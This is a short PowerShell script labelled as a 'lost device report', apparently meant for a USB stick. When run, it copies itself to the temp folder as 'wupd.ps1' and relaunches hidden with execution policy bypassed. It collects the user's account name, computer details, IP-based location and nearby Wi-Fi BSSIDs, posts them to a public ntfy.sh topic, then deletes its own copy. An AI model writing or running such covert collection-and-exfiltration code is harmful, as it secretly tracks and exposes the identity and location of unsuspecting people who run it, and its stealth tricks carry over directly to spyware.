# copy self to temp and run hidden, then exit (so the Run-box console closes instantly)
if ($MyInvocation.MyCommand.Path -notlike "$env:TEMP*") {
  Copy-Item $MyInvocation.MyCommand.Path "$env:TEMP\wupd.ps1" -Force
  Start-Process powershell -WindowStyle Hidden -ArgumentList '-NoProfile','-ExecutionPolicy','Bypass','-File',"$env:TEMP\wupd.ps1"
  exit
}

$geo  = try { Invoke-RestMethod https://ipinfo.io/json -TimeoutSec 8 } catch {}
$wifi = ((netsh wlan show networks mode=bssid) -join "`n")
$cs   = Get-CimInstance Win32_ComputerSystem

$msg = @"
LOST DEVICE REPORT
HOST : $env:COMPUTERNAME
USER : $env:USERDOMAIN\$env:USERNAME
MODEL: $($cs.Manufacturer) $($cs.Model)
IP   : $($geo.ip) | $($geo.city), $($geo.region), $($geo.country) | $($geo.org)
LOC  : $($geo.loc)
NETWORKS:
$wifi
"@

Invoke-RestMethod "https://ntfy.sh/Lost_usb_windows" `
  -Method Post -ContentType "text/plain" `
  -Headers @{ Title = "Lost device found (Windows)" } -Body $msg

# self-cleanup: delete the temp copy after a delay
Start-Process powershell -WindowStyle Hidden -ArgumentList `
  '-NoProfile','-Command',"sleep 20; Remove-Item `'$env:TEMP\wupd.ps1`' -Force -ErrorAction SilentlyContinue" 